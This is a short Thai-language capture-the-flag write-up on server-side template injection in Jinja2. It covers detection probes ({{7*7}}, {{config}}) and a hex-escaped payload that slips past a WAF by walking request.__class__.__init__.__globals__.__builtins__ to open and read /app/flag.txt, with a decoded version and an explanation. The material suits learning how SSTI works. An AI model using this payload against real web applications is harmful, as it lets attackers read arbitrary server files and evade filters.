# Server-Side template Injection (SSTI)
- ใช้ template engine ฝั่ง server เช่น jinja2, twig = ใส่ template syntax จะอ่านไฟล์จากเครื่อง server ได้โดยตรง
## jinja 2
 = ตัวจัดรูปแบบหน้าเว็บของ python มันจะรับข้อมูลจาก python แล้วไปแทรกใส่ไฟล์ html 
* ``{{...}}`` = พิมพ์ผลลัพธ์ เช่น expression/variable
* ``{%...%}`` = ใช้เขียนตรรกะ เช่น {% for %}, {% if %}
* __check ว่าเป็น ssti:__ {{ 7*7 }} => output = 49 ***browser ไม่มีทางคิดเลขเองได้ ดังนั้นถ้าผลลัพธ์เป็น 49 != xss/ {{config}} => output = <Config {...}>

## Let's solve
* เพราะว่า WAF ของเว็บไซต์ดักจับหลายคำเกิน พอพิมพ์ไปเลยขึ้นหน้า GG Noob Hacker >> แก้ด้วยการแปลงคำสั่งเป็น hex
 ``` jinja2
 {{ request['\x5f\x5f\x63\x6c\x61\x73\x73\x5f\x5f']
 ['\x5f\x5f\x69\x6e\x69\x74\x5f\x5f']
 ['\x5f\x5f\x67\x6c\x6f\x62\x61\x6c\x73\x5f\x5f']
 ['\x5f\x5f\x62\x75\x69\x6c\x74\x69\x6e\x73\x5f\x5f']
 ['\x6f\x70\x65\x6e']('/app/flag.txt').read() }}
 ```
 แปลงเป็นภาษาปกติจะได้ 
 ```jinja2
 {{ request['__class__']['__init__']['__globals__']
 ['__builtins__']['open']('/app/flag.txt').read() }}
 ```
 __อธิบาย__
 ```
 * request = HTTP Request
 * ['__class__'] / .class = attribute ที่บอกว่า class นั้นสร้างมาจาก class อะไร
 * ['__init__'] = constructor function
 * ['__globals__'] = dictionary เก็บตัวแปรและฟังก์ชั่นทั้งหมดที่อยู่ในไฟล์ (โมดูล)
 * ['__buildins__'] = เรียกใช้คำสั่งพื้นฐานใน python
 * ['open'] ('/app/flag.txt').read() = อ่านไฟล์
```
